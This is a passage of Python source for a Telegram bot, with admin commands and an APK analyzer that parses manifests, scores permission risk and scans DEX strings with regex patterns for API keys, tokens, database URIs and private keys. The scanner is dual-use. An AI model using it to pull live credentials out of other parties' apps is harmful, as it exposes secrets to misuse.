#!/usr/bin/env python3
# Auto-split from aicmd.py (Website Downloader Bot v17.0)
@admin_only
async def cmd_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    async with db_lock:
        db = _load_db_sync()
    await _send_admin_panel(update.message, db)

@admin_only
async def cmd_ban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/ban <id>`", parse_mode='Markdown')
    target = context.args[0]
    async with db_lock:
        db = _load_db_sync()
        if target in db["users"]:
            db["users"][target]["banned"] = True
            _save_db_sync(db)
            await update.effective_message.reply_text(f"🚫 `{target}` banned", parse_mode='Markdown')
        else:
            await update.effective_message.reply_text(f"❌ `{target}` မတွေ့ပါ", parse_mode='Markdown')

@admin_only
async def cmd_unban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/unban <id>`", parse_mode='Markdown')
    target = context.args[0]
    async with db_lock:
        db = _load_db_sync()
        if target in db["users"]:
            db["users"][target]["banned"] = False
            _save_db_sync(db)
            await update.effective_message.reply_text(f"✅ `{target}` unbanned", parse_mode='Markdown')
        else:
            await update.effective_message.reply_text(f"❌ `{target}` မတွေ့ပါ", parse_mode='Markdown')

@admin_only
async def cmd_setlimit(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if len(context.args) < 2:
        return await update.effective_message.reply_text(
            "Usage:\n`/setlimit global 5`\n`/setlimit <id> 3`\n`/setlimit <id> 0` = unlimited",
            parse_mode='Markdown'
        )
    target, num_str = context.args[0], context.args[1]
    try: num = int(num_str)
    except: return await update.effective_message.reply_text("❌ Number ထည့်ပါ")
    async with db_lock:
        db = _load_db_sync()
        if target == "global":
            db["settings"]["global_daily_limit"] = num
            _save_db_sync(db)
            await update.effective_message.reply_text(f"✅ Global → `{num}`", parse_mode='Markdown')
        elif target in db["users"]:
            db["users"][target]["daily_limit"] = None if num==0 else num
            _save_db_sync(db)
            await update.effective_message.reply_text(f"✅ `{target}` → `{num}`", parse_mode='Markdown')
        else:
            await update.effective_message.reply_text(f"❌ မတွေ့ပါ", parse_mode='Markdown')

@admin_only
async def cmd_userinfo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/userinfo <id>`", parse_mode='Markdown')
    target = context.args[0]
    async with db_lock:
        db = _load_db_sync()
    if target not in db["users"]:
        return await update.effective_message.reply_text(f"❌ `{target}` မတွေ့ပါ", parse_mode='Markdown')
    u   = db["users"][target]
    lim = u.get("daily_limit") or db["settings"]["global_daily_limit"]
    recent = "\n".join(
        f"  {'✅' if d['status']=='success' else '❌'} `{d['url'][:40]}` {d['time']}"
        for d in reversed(u.get("downloads",[])[-5:])
    ) or "  (none)"
    await update.effective_message.reply_text(
        f"👤 *{u['name']}* (`{target}`)\n"
        f"🚫 Banned: {'Yes' if u['banned'] else 'No'}\n"
        f"📅 Limit: `{lim}` | Today: `{u['count_today']}`\n"
        f"📦 Total: `{u['total_downloads']}`\n\nRecent:\n{recent}",
        parse_mode='Markdown'
    )

@admin_only
async def cmd_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/broadcast <msg>`", parse_mode='Markdown')
    text = ' '.join(context.args)
    async with db_lock:
        db = _load_db_sync()
    sent = failed = skipped = 0
    status_msg = await update.effective_message.reply_text("📢 Broadcasting... 0 sent")
    for idx, uid_str in enumerate(db["users"]):
        try:
            await context.bot.send_message(int(uid_str), f"📢 *Admin*\n\n{text}", parse_mode='Markdown')
            sent += 1
            await asyncio.sleep(0.05)          # 20 msgs/sec ကို မကျော်ဖို့
        except RetryAfter as e:
            wait = e.retry_after + 2
            logger.warning("Broadcast RetryAfter: sleeping %ds", wait)
            await asyncio.sleep(wait)
            try:                               # retry once after flood wait
                await context.bot.send_message(int(uid_str), f"📢 *Admin*\n\n{text}", parse_mode='Markdown')
                sent += 1
            except Exception:
                failed += 1
        except Exception:
            failed += 1
        if (idx + 1) % 10 == 0:              # progress every 10 users
            try:
                await status_msg.edit_text(f"📢 Broadcasting... `{sent}` sent | `{failed}` failed")
            except Exception:
                pass
    await status_msg.edit_text(f"✅ Broadcast ပြီးပါပြီ\n✉️ Sent: `{sent}` | ❌ Failed: `{failed}`", parse_mode='Markdown')

@admin_only
async def cmd_allusers(update: Update, context: ContextTypes.DEFAULT_TYPE):
    async with db_lock:
        db = _load_db_sync()
    if not db["users"]: return await update.effective_message.reply_text("Empty")
    lines = ["👥 *Users*\n"]
    for uid, u in list(db["users"].items())[:30]:
        icon = "🚫" if u["banned"] else "✅"
        lines.append(f"{icon} `{uid}` — {u['name']} | {u['total_downloads']} DL")
    await update.effective_message.reply_text("\n".join(lines), parse_mode='Markdown')

@admin_only
async def cmd_setpages(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/setpages 50`")
    async with db_lock:
        db = _load_db_sync()
        db["settings"]["max_pages"] = int(context.args[0])
        _save_db_sync(db)
    await update.effective_message.reply_text(f"✅ Max pages → `{context.args[0]}`", parse_mode='Markdown')

@admin_only
async def cmd_setassets(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/setassets 500`")
    async with db_lock:
        db = _load_db_sync()
        db["settings"]["max_assets"] = int(context.args[0])
        _save_db_sync(db)
    await update.effective_message.reply_text(f"✅ Max assets → `{context.args[0]}`", parse_mode='Markdown')




# ══════════════════════════════════════════════════
# 📱  APP / APK / IPA / ZIP ANALYZER (Enhanced v2.0)
# ══════════════════════════════════════════════════

class APKMetadataExtractor:
    """AndroidManifest.xml ကနေ အသုံးဝင်သောအချက်အလက် ကောက်ယူခြင်း"""
    
    def __init__(self, apk_path: str):
        self.apk_path = apk_path
        self.manifest_data = {}
        self.parsed = False
    
    def parse_manifest(self) -> Dict:
        """AndroidManifest.xml ကွဲခွာခြင်း"""
        try:
            with zipfile.ZipFile(self.apk_path, 'r') as zf:
                if 'AndroidManifest.xml' in zf.namelist():
                    manifest_bytes = zf.read('AndroidManifest.xml')
                    self.manifest_data = self._decode_binary_xml(manifest_bytes)
                    self.parsed = True
        except Exception as e:
            self.manifest_data = {"error": str(e)}
        
        return self.manifest_data
    
    def _decode_binary_xml(self, data: bytes) -> Dict:
        """Binary Android XML format ကုတ်စာ ပြန်လည်ခွဲခြင်း"""
        if not data or len(data) < 8:
            return {}
        
        result = {
            "package": "",
            "version_code": "",
            "version_name": "",
            "min_sdk": None,
            "target_sdk": None,
            "max_sdk": None,
            "debuggable": False,
            "permissions": [],
            "uses_features": [],
            "activities": [],
            "services": [],
            "receivers": [],
            "providers": [],
            "intent_filters": defaultdict(list),
        }
        
        try:
            # Package name ရှာခြင်း
            pkg_match = re.search(rb'package="([^"]+)"', data)
            if pkg_match:
                result["package"] = pkg_match.group(1).decode('utf-8', errors='ignore')
            
            # Version
            v_code = re.search(rb'versionCode="(\d+)"', data)
            v_name = re.search(b'versionName="([^"]*)"', data)
            if v_code:
                result["version_code"] = v_code.group(1).decode('utf-8', errors='ignore')
            if v_name:
                result["version_name"] = v_name.group(1).decode('utf-8', errors='ignore')
            
            # SDK versions
            min_sdk = re.search(rb'minSdkVersion=(?:"(\d+)"|[^>]*?value="(\d+)")', data)
            target_sdk = re.search(rb'targetSdkVersion=(?:"(\d+)"|[^>]*?value="(\d+)")', data)
            max_sdk = re.search(rb'maxSdkVersion=(?:"(\d+)"|[^>]*?value="(\d+)")', data)
            
            if min_sdk:
                result["min_sdk"] = int((min_sdk.group(1) or min_sdk.group(2) or b'0').decode())
            if target_sdk:
                result["target_sdk"] = int((target_sdk.group(1) or target_sdk.group(2) or b'0').decode())
            if max_sdk:
                result["max_sdk"] = int((max_sdk.group(1) or max_sdk.group(2) or b'0').decode())
            
            # Debuggable flag
            if b'android:debuggable="true"' in data:
                result["debuggable"] = True
            
            # Permissions
            for match in re.finditer(rb'<uses-permission[^>]*android:name="([^"]+)"', data):
                perm = match.group(1).decode('utf-8', errors='ignore')
                result["permissions"].append(perm)
            
        except Exception:
            pass
        
        return result
    
    def extract_certificate_info(self) -> List[Dict]:
        """Certificate အချက်အလက် ကောက်ယူခြင်း"""
        certs = []
        try:
            with zipfile.ZipFile(self.apk_path, 'r') as zf:
                for cert_file in zf.namelist():
                    if 'META-INF' in cert_file and (cert_file.endswith('.RSA') or cert_file.endswith('.EC')):
                        cert_data = zf.read(cert_file)
                        certs.append({
                            "file": cert_file,
                            "size": len(cert_data),
                            "type": "RSA" if ".RSA" in cert_file else "EC",
                        })
        except Exception:
            pass
        
        return certs


# ══════════════════════════════════════════════════════════════════════════
# 2️⃣  BINARY STRING EXTRACTION — DEX ထဲက Strings
# ══════════════════════════════════════════════════════════════════════════

class BinaryStringExtractor:
    """DEX ဖိုင်ထဲက အဓိက string တွေ ကောက်ယူခြင်း"""
    
    SECRET_PATTERNS = {
        "Google API Key": r"AIza[0-9A-Za-z\-_]{35}",
        "AWS Access Key": r"AKIA[0-9A-Z]{16}",
        "AWS Secret Key": r"aws_secret_access_key\s*=\s*['\"]([^'\"]{20,})['\"]",
        
        "Firebase Project": r"['\"]https://[a-z0-9-]+\.firebaseio\.com['\"]",
        "Firebase Config": r"\"projectId\":\s*\"([^\"]+)\"",
        
        "Stripe Live Key": r"sk_live_[0-9a-zA-Z]{24,}",
        "Stripe Test Key": r"sk_test_[0-9a-zA-Z]{24,}",
        
        "Slack Token": r"xox[baprs]-[0-9]{10,13}-[0-9]{10,13}-[0-9a-zA-Z]{24,32}",
        "GitHub Token": r"ghp_[0-9a-zA-Z]{36}",
        
        "MongoDB URI": r"mongodb(\+srv)?://[^\s\"\']+(:[^\s\"\']+)?@[^\s\"\']+",
        "MySQL Connection": r"mysql://[^\s\"\']+(:[^\s\"\']+)?@[^\s\"\']+",
        "PostgreSQL": r"postgresql://[^\s\"\']+(:[^\s\"\']+)?@[^\s\"\']+",
        
        "Private Key": r"-----BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY",
        "JWT Token": r"eyJ[A-Za-z0-9_\-\.]{20,}",
        
        "Hardcoded Password": r"(password|passwd|pwd|secret|api_key)\s*[=:]\s*['\"]([^'\"]{5,})['\"]",
        
        "IP Address": r"\b(?:192\.168|10\.|172\.(?:1[6-9]|2[0-9]|3[01]))\.\d{1,3}\.\d{1,3}\b",
        "Localhost": r"(localhost|127\.0\.0\.1):(\d+)",
        
        "Tor Hidden Service": r"[a-z2-7]{16,56}\.onion",
    }
    
    @staticmethod
    def extract_from_dex(apk_path: str, progress_callback: Callable = None) -> Dict:
        """DEX ဖိုင်ထဲက string တွေ ကောက်ယူခြင်း"""
        
        results = {
            "urls": set(),
            "api_endpoints": set(),
            "domains": set(),
            "secrets": defaultdict(list),
            "suspicious_strings": [],
            "hardcoded_ips": set(),
            "websocket_urls": set(),
        }
        
        try:
            with zipfile.ZipFile(apk_path, 'r') as zf:
                dex_files = [f for f in zf.namelist() if f.endswith('.dex')]
                
                if progress_callback:
                    progress_callback(f"🔍 Found `{len(dex_files)}` DEX files")
                
                for dex_idx, dex_file in enumerate(dex_files):
                    if progress_callback:
                        progress_callback(f"📖 Parsing {dex_idx+1}/{len(dex_files)}: `{dex_file}`")
                    
                    dex_data = zf.read(dex_file)
                    strings = BinaryStringExtractor._extract_strings_from_dex(dex_data)
                    
                    for string in strings:
                        # URLs
                        if string.startswith(('http://', 'https://', 'ws://', 'wss://')):
                            results["urls"].add(string)
                            if 'ws' in string:
                                results["websocket_urls"].add(string)
                            try:
                                from urllib.parse import urlparse
                                domain = urlparse(string).netloc
                                if domain:
                                    results["domains"].add(domain)
                            except:
                                pass
                        
                        # API paths
                        if string.startswith('/api/'):
                            results["api_endpoints"].add(string)
                        
                        # Secrets
                        for secret_name, pattern in BinaryStringExtractor.SECRET_PATTERNS.items():
                            if re.search(pattern, string, re.IGNORECASE):
                                results["secrets"][secret_name].append(string[:80])
                        
                        # Suspicious
                        if any(keyword in string.lower() for keyword in 
                               ['password', 'secret', 'token', 'key', 'credential']):
                            if len(string) > 8:
                                results["suspicious_strings"].append(string[:60])
        
        except Exception as e:
            if progress_callback:
                progress_callback(f"⚠️ Error extracting DEX: `{e}`")
        
        return results
    
    @staticmethod
    def _extract_strings_from_dex(dex_data: bytes) -> List[str]:
        """DEX string pool ကွဲခွာခြင်း"""
        strings = []
        
        try:
            current_string = b''
            for byte in dex_data:
                if 32 <= byte <= 126:  # Printable ASCII
                    current_string += bytes([byte])
                elif byte == 0 and len(current_string) > 3:
                    try:
                        strings.append(current_string.decode('utf-8', errors='ignore'))
                    except:
                        pass
                    current_string = b''
                elif byte > 126:
                    if len(current_string) > 3:
                        try:
                            strings.append(current_string.decode('utf-8', errors='ignore'))
                        except:
                            pass
                    current_string = b''
        except Exception:
            pass
        
        return strings


# ══════════════════════════════════════════════════════════════════════════
# 3️⃣  PERMISSION RISK ANALYSIS
# ══════════════════════════════════════════════════════════════════════════

class PermissionRiskAnalyzer:
    """ခွင့်ခြင်းများ၏ အန္တရာယ်ကို အဆင့်ခွဲခြည်း"""
    
    RISK_LEVELS = {
        "CRITICAL": [
            "android.permission.WRITE_SECURE_SETTINGS",
            "android.permission.INSTALL_PACKAGES",
            "android.permission.DELETE_PACKAGES",
            "android.permission.WRITE_SYSTEM_PARTITIONS",
        ],
        "HIGH": [
            "android.permission.ACCESS_FINE_LOCATION",
            "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.READ_CALL_LOG",
            "android.permission.READ_SMS",
            "android.permission.SEND_SMS",
            "android.permission.RECORD_AUDIO",
            "android.permission.CAMERA",
            "android.permission.GET_ACCOUNTS",
            "android.permission.READ_CONTACTS",
            "android.permission.WRITE_CONTACTS",
        ],
        "MEDIUM": [
            "android.permission.INTERNET",
            "android.permission.ACCESS_NETWORK_STATE",
            "android.permission.READ_EXTERNAL_STORAGE",
            "android.permission.WRITE_EXTERNAL_STORAGE",
        ]
    }
    
    SUSPICIOUS_COMBINATIONS = [
        {
            "permissions": ["android.permission.ACCESS_FINE_LOCATION", "android.permission.INTERNET"],
            "risk": "📍 Location tracking + network",
            "severity": "🔴 HIGH"
        },
        {
            "permissions": ["android.permission.RECORD_AUDIO", "android.permission.INTERNET"],
            "risk": "🎙️ Audio recording + network",
            "severity": "🔴 HIGH"
        },
        {
            "permissions": ["android.permission.CAMERA", "android.permission.INTERNET"],
            "risk": "📷 Camera + network",
            "severity": "🔴 HIGH"
        },
        {
            "permissions": ["android.permission.READ_CONTACTS", "android.permission.INTERNET"],
            "risk": "👥 Contact reading + network",
            "severity": "🟠 MEDIUM"
        },
        {
            "permissions": ["android.permission.READ_SMS", "android.permission.INTERNET"],
            "risk": "💬 SMS reading + network",
            "severity": "🔴 HIGH"
        },
    ]
    
    @staticmethod
    def analyze(permissions: List[str]) -> Dict:
        """ခွင့်ခြင်း အန္တရာယ် ခွဲခြည်း"""
        
        result = {
            "by_level": {},
            "risk_score": 0,
            "suspicious_combinations": [],
            "recommendations": [],
        }
        
        perm_set = set(permissions)
        
        for level, perms in PermissionRiskAnalyzer.RISK_LEVELS.items():
            matched = [p for p in perms if p in perm_set]
            if matched:
                result["by_level"][level] = matched
                if level == "CRITICAL":
                    result["risk_score"] += len(matched) * 25
                elif level == "HIGH":
                    result["risk_score"] += len(matched) * 15
                else:
                    result["risk_score"] += len(matched) * 5
        
        for combo in PermissionRiskAnalyzer.SUSPICIOUS_COMBINATIONS:
            if all(p in perm_set for p in combo["permissions"]):
                result["suspicious_combinations"].append({
                    "permissions": combo["permissions"],
                    "risk": combo["risk"],
                    "severity": combo["severity"]
                })
        
        result["risk_score"] = min(100, result["risk_score"])
        
        if result["risk_score"] >= 80:
            result["recommendations"].append("🔴 အလွန်အန္တရာယ်")
        elif result["risk_score"] >= 50:
            result["recommendations"].append("🟠 အန္တရာယ်ရှိသည်")
        else:
            result["recommendations"].append("🟢 အရေးမကြီး")
        
        return result


# ══════════════════════════════════════════════════════════════════════════
# 4️⃣  FILE STRUCTURE ANALYSIS
# ══════════════════════════════════════════════════════════════════════════

class APKFileAnalyzer:
    """APK ထဲက ဖိုင်အမျိုးအစားများ ခွဲခွာခြည်း"""
    
    @staticmethod
    def analyze_structure(apk_path: str, progress_callback: Callable = None) -> Dict:
        """APK ဖိုင်သဲတည်ဆောင်ပုံ ခွဲခွာခြည်း"""
        
        result = {
            "native_libraries": [],
            "dex_files": [],
            "web_content": {
                "html": [],
                "js": [],
                "css": [],
                "suspect_js": [],
            },
            "config_files": [],
            "databases": [],
            "archives": [],
            "total_files": 0,
            "file_distribution": defaultdict(int),
            "largest_files": [],
        }
        
        try:
            with zipfile.ZipFile(apk_path, 'r') as zf:
                files = zf.namelist()
                result["total_files"] = len(files)
                
                if progress_callback:
                    progress_callback(f"📦 Total files: `{len(files)}`")
                
                largest = []
                
                for filename in files:
                    if filename.endswith('.so'):
                        arch = filename.split('/')[-2] if '/' in filename else "unknown"
                        result["native_libraries"].append({
                            "file": filename,
                            "arch": arch,
                        })
                    
                    elif filename.endswith('.dex'):
                        result["dex_files"].append(filename)
                    
                    elif filename.endswith(('.html', '.htm')):
                        result["web_content"]["html"].append(filename)
                    
                    elif filename.endswith('.js'):
                        result["web_content"]["js"].append(filename)
                        try:
                            content = zf.read(filename).decode('utf-8', errors='ignore')
                            if re.search(r'(eval|Function\(|exec)\s*\(', content):
                                result["web_content"]["suspect_js"].append(filename)
                        except:
                            pass
                    
                    elif filename.endswith('.css'):
                        result["web_content"]["css"].append(filename)
                    
                    elif filename.endswith(('.json', '.xml', '.properties', '.yaml', '.yml')):
                        result["config_files"].append(filename)
                    
                    elif filename.endswith(('.db', '.sqlite', '.sqlite3')):
                        result["databases"].append(filename)
                    
                    elif filename.endswith(('.zip', '.tar', '.gz', '.rar')):
                        result["archives"].append(filename)
                    
                    ext = os.path.splitext(filename)[1].lower() or "no_ext"
                    result["file_distribution"][ext] += 1
                    
                    file_size = zf.getinfo(filename).file_size
                    if len(largest) < 10:
                        largest.append((filename, file_size))
                    else:
                        largest.sort(key=lambda x: -x[1])
                        if file_size > largest[-1][1]:
                            largest[-1] = (filename, file_size)
                
                result["largest_files"] = [
                    {"file": f[0], "size_kb": f[1]/1024}
                    for f in sorted(largest, key=lambda x: -x[1])[:5]
                ]
        
        except Exception as e:
            if progress_callback:
                progress_callback(f"⚠️ Error: `{e}`")
        
        return result


# ══════════════════════════════════════════════════════════════════════════
# 5️⃣  MAIN ANALYSIS ENGINE
# ══════════════════════════════════════════════════════════════════════════

def analyze_apk_enhanced(apk_path: str, progress_callback: Callable = None) -> Dict:
    """အသုံးဝင်သောအချက်အလက် များများ APK analysis"""
    
    if progress_callback:
        progress_callback("🔍 Phase 1: Metadata ကောက်ယူခြင်း...")
    
    extractor = APKMetadataExtractor(apk_path)
    metadata = extractor.parse_manifest()
    
    if progress_callback:
        progress_callback("🔍 Phase 2: Binary strings ကောက်ယူခြင်း...")
    
    binary_data = BinaryStringExtractor.extract_from_dex(apk_path, progress_callback)
    
    if progress_callback:
        progress_callback("🔍 Phase 3: ခွင့်ခြင်း အန္တရာယ် ခွဲခွာခြည်း...")
    
    permissions = metadata.get("permissions", [])
    permission_risk = PermissionRiskAnalyzer.analyze(permissions)
    
    if progress_callback:
        progress_callback("🔍 Phase 4: ဖိုင်သဲ ခွဲခွာခြည်း...")
    
    file_analysis = APKFileAnalyzer.analyze_structure(apk_path, progress_callback)
    
    # Combine results
    final_result = {
        "timestamp": datetime.now().isoformat(),
        "file_path": apk_path,
        "file_name": os.path.basename(apk_path),
        "file_type": "APK",
        "file_size_mb": os.path.getsize(apk_path) / 1024 / 1024,
        
        "metadata": metadata,
        "binary_analysis": {
            "urls": list(binary_data.get("urls", [])),
            "api_endpoints": list(binary_data.get("api_endpoints", [])),
            "domains": list(binary_data.get("domains", [])),
            "secrets": dict(binary_data.get("secrets", {})),
            "suspicious_strings": binary_data.get("suspicious_strings", []),
            "hardcoded_ips": list(binary_data.get("hardcoded_ips", [])),
            "websocket_urls": list(binary_data.get("websocket_urls", [])),
        },
        "permission_analysis": permission_risk,
        "file_analysis": file_analysis,
        
        "summary": {
            "total_files": file_analysis["total_files"],
            "unique_urls": len(binary_data["urls"]),
            "unique_domains": len(binary_data["domains"]),
            "api_endpoints": len(binary_data["api_endpoints"]),
            "secrets_detected": len(binary_data["secrets"]),
            "risk_score": permission_risk["risk_score"],
            "is_debuggable": metadata.get("debuggable", False),
            "native_libraries": len(file_analysis["native_libraries"]),
            "dex_files": len(file_analysis["dex_files"]),
            "web_content_detected": bool(file_analysis["web_content"]["html"] or 
                                         file_analysis["web_content"]["js"]),
        }
    }
    
    return final_result


# ══════════════════════════════════════════════════════════════════════════
# 📱 INTEGRATION GUIDE — Bot ထဲတွင် အဖွဲ့ခွဲခြင်း
# ══════════════════════════════════════════════════════════════════════════

"""
STEP 1: Bot ဖိုင်သို့ Import ထည့်သွင်းခြင်း
═════════════════════════════════════════════

Add this to your bot file (line 26-30 အနီးတွင်):

    from enhanced_apk_analyzer import analyze_apk_enhanced

STEP 2: analyze_app_file() Function အစားထိုးခြင်း
═════════════════════════════════════════════

Replace existing analyze_app_file() function with:

    def analyze_app_file(filepath: str, progress_cb=None) -> dict:
        '''APK analysis — enhanced version'''
        try:
            result = analyze_apk_enhanced(filepath, progress_cb)
            
            # Compatibility layer for existing code
            result["urls"] = result["binary_analysis"].get("urls", [])
            result["api_paths"] = result["binary_analysis"].get("api_endpoints", [])
            result["ws_urls"] = result["binary_analysis"].get("websocket_urls", [])
            result["secrets"] = result["binary_analysis"].get("secrets", {})
            result["source_files"] = result["file_analysis"].get("config_files", [])[:10]
            result["app_info"] = result.get("metadata", {})
            result["stats"] = {
                "total_files": result["file_analysis"]["total_files"],
                "text_files_scanned": len(result["binary_analysis"]["domains"]),
                "unique_urls": len(result["binary_analysis"]["urls"]),
                "api_paths": len(result["binary_analysis"]["api_endpoints"]),
                "ws_urls": len(result["binary_analysis"]["websocket_urls"]),
                "secret_types": len(result["binary_analysis"]["secrets"]),
            }
            result["errors"] = []
            
            if progress_cb:
                progress_cb("✅ Analysis complete!")
            
            return result
        except Exception as e:
            return {
                "file_type": "APK",
                "file_size_mb": os.path.getsize(filepath) / 1024 / 1024,
                "urls": [],
                "api_paths": [],
                "ws_urls": [],
                "secrets": {},
                "source_files": [],
                "app_info": {},
                "stats": {},
                "errors": [str(e)],
            }

STEP 3: Message Formatting အဆင့်မြှင့်တင်ခြင်း
═════════════════════════════════════════════

In handle_app_upload() function (line ~5419), replace message building with:

    # Extract data
    summary = result.get("summary", {})
    perm_risk = result.get("permission_analysis", {})
    binary = result.get("binary_analysis", {})
    file_analysis = result.get("file_analysis", {})
    risk_score = perm_risk.get("risk_score", 0)
    
    # Risk color
    if risk_score >= 80:
        risk_icon = "🔴"
    elif risk_score >= 50:
        risk_icon = "🟠"
    else:
        risk_icon = "🟢"
    
    lines = [
        f"🔍 *APK Deep Analysis*",
        f"━━━━━━━━━━━━━━━━━━━━",
        f"📦 {result.get('file_type')} | 💾 {result.get('file_size_mb', 0):.2f}MB",
        f"{risk_icon} *Risk: {risk_score}/100*",
        "",
        f"📱 *App Info:*",
        f"  • Package: `{result.get('app_info', {}).get('package', 'N/A')}`",
        f"  • Version: `{result.get('app_info', {}).get('version_name', '?')}`",
        f"  • Target SDK: `{result.get('app_info', {}).get('target_sdk', '?')}`",
        f"  • Debuggable: `{result.get('app_info', {}).get('debuggable', False)}`",
        "",
    ]
    
    # Permissions
    crit_perms = perm_risk.get("by_level", {}).get("CRITICAL", [])
    if crit_perms:
        lines.append(f"🔑 *Critical Permissions ({len(crit_perms)}):*")
        for p in crit_perms[:5]:
            lines.append(f"  🔴 `{p.split('.')[-1]}`")
        lines.append("")
    
    # Suspicious combinations
    suspicious = perm_risk.get("suspicious_combinations", [])
    if suspicious:
        lines.append(f"⚠️ *Suspicious Patterns:*")
        for combo in suspicious[:3]:
            lines.append(f"  • {combo.get('risk')}")
        lines.append("")
    
    # Secrets
    secrets = binary.get("secrets", {})
    if secrets:
        lines.append(f"🔑 *Secrets Found:*")
        for secret_type, items in list(secrets.items())[:8]:
            icon = "🔴" if "Key" in secret_type else "🟡"
            lines.append(f"  {icon} `{secret_type}`: `{len(set(items))}`")
        lines.append("")
    
    # Domains
    domains = binary.get("domains", [])
    if domains:
        lines.append(f"🌐 *Hosts ({len(domains)}):*")
        for domain in sorted(list(domains))[:10]:
            lines.append(f"  🔵 `{domain}`")
        if len(domains) > 10:
            lines.append(f"  _...and {len(domains)-10} more_")
    
    tg_text = "\\n".join(lines)
    await msg.edit_text(tg_text[:4000], parse_mode='Markdown')
    
    # Send detailed JSON
    import io as _io
    report = json.dumps(result, indent=2, default=str)
    buf = _io.BytesIO(report.encode())
    await context.bot.send_document(
        chat_id=update.effective_chat.id,
        document=buf,
        filename=f"apk_analysis_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json",
        caption="📄 Full Analysis Report"
    )

STEP 4: အုံးဆည်းခြင်း ပြီးခွင့်များ
═════════════════════════════════════════════

- Imports ထည့်သွင်းခြင်း
- analyze_app_file() အစားထိုးခြင်း
- Message formatting အစားထိုးခြင်း
- Bot စမ်းသပ်ခြင်း (APK upload)
- Log မှတ်တမ်းတင်ခြင်း အုံးဆည်းခြင်း

"""


# ══════════════════════════════════════════════════════════════════════════
# 🧪 TESTING & CLI USAGE
# ══════════════════════════════════════════════════════════════════════════


# ──────────────────────────────────────────────────
# Compatibility wrapper for existing code
# ──────────────────────────────────────────────────

def analyze_app_file(filepath: str, progress_cb=None) -> dict:
    """APK analysis — enhanced version with full compatibility"""
    try:
        result = analyze_apk_enhanced(filepath, progress_cb)
        
        # Compatibility layer for existing code
        result["urls"] = result["binary_analysis"].get("urls", [])
        result["api_paths"] = result["binary_analysis"].get("api_endpoints", [])
        result["ws_urls"] = result["binary_analysis"].get("websocket_urls", [])
        result["secrets"] = result["binary_analysis"].get("secrets", {})
        result["source_files"] = result["file_analysis"].get("config_files", [])[:10]
        result["app_info"] = result.get("metadata", {})
        result["stats"] = {
            "total_files": result["file_analysis"]["total_files"],
            "text_files_scanned": len(result["binary_analysis"]["domains"]),
            "unique_urls": len(result["binary_analysis"]["urls"]),
            "api_paths": len(result["binary_analysis"]["api_endpoints"]),
            "ws_urls": len(result["binary_analysis"]["websocket_urls"]),
            "secret_types": len(result["binary_analysis"]["secrets"]),
        }
        result["errors"] = []
        
        if progress_cb:
            progress_cb("✅ Analysis complete!")
        
        return result
    
    except Exception as e:
        logger.error(f"APK analysis failed: {e}")
        return {
            "file_type": "APK",
            "file_size_mb": os.path.getsize(filepath) / 1024 / 1024,
            "urls": [],
            "api_paths": [],
            "ws_urls": [],
            "secrets": {},
            "source_files": [],
            "app_info": {},
            "stats": {},
            "errors": [str(e)],
        }



async def cmd_appassets(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/appassets — Extract specific asset types from uploaded APK/IPA/ZIP"""
    uid = update.effective_user.id

    # Force join check
    if not await check_force_join(update, context):
        return

    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(f"⏳ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    # Check if user has a recently uploaded file
    async with db_lock:
        db = _load_db_sync()
    u = get_user(db, uid)
    last_app = u.get("last_uploaded_app")

    if not last_app or not os.path.exists(last_app):
        await update.effective_message.reply_text(
            "📦 *APK Asset Extractor*\n\n"
            "APK / IPA / ZIP / JAR ဖိုင်ကို ဦးစွာ Chat ထဲ Upload လုပ်ပါ\n"
            "Upload ပြီးရင် `/appassets` ကို ရိုက်ပြီး Category ရွေးပါ\n\n"
            "Extract လုပ်နိုင်သော Category များ:\n"
            "🖼 `images` — PNG, JPG, SVG, WebP\n"
            "🎵 `audio` — MP3, WAV, OGG, AAC\n"
            "🎬 `video` — MP4, WebM, MKV\n"
            "📐 `layouts` — XML Layout files\n"
            "⚙️ `dex` — classes.dex (bytecode)\n"
            "🔧 `so_libs` — .so Native libraries\n"
            "🔤 `fonts` — TTF, OTF, WOFF\n"
            "🔒 `certs` — PEM, CER, Keystores\n"
            "📋 `configs` — JSON, YAML, Properties\n"
            "📝 `scripts` — JS, Python, Shell\n"
            "📄 `docs` — PDF, TXT, HTML\n"
            "🗜 `archives` — ZIP, TAR, GZ",
            parse_mode='Markdown'
        )
        return

    # Parse category args
    valid_cats = set(_ASSET_CATEGORIES.keys())
    wanted_cats = set()
    if context.args:
        for a in context.args:
            a = a.lower().strip()
            if a == "all":
                wanted_cats = valid_cats.copy()
                break
            if a in valid_cats:
                wanted_cats.add(a)

    if not wanted_cats:
        # Build selection keyboard
        rows = []
        cats_list = list(valid_cats)
        for i in range(0, len(cats_list), 3):
            row = [InlineKeyboardButton(c, callback_data=f"apa_{c}") for c in cats_list[i:i+3]]
            rows.append(row)
        rows.append([InlineKeyboardButton("📦 ALL Categories", callback_data="apa_all")])
        await update.effective_message.reply_text(
            "📦 *Extract လုပ်မည့် Category ရွေးပါ:*\n\n"
            "_(သို့မဟုတ်)_ `/appassets images audio layouts` ဟု ရိုက်နိုင်သည်",
            reply_markup=InlineKeyboardMarkup(rows),
            parse_mode='Markdown'
        )
        return

    await _do_appassets_extract(update, context, last_app, wanted_cats)


async def _do_appassets_extract(update, context, filepath: str, wanted_cats: set):
    import io
    fname = os.path.basename(filepath)
    msg = await update.effective_message.reply_text(
        f"📦 *Asset Extractor — `{fname}`*\n\n"
        f"Categories: `{', '.join(sorted(wanted_cats))}`\n"
        "⏳ Extracting...",
        parse_mode='Markdown'
    )
    progress_q = []

    async def _prog():
        while True:
            await asyncio.sleep(2)
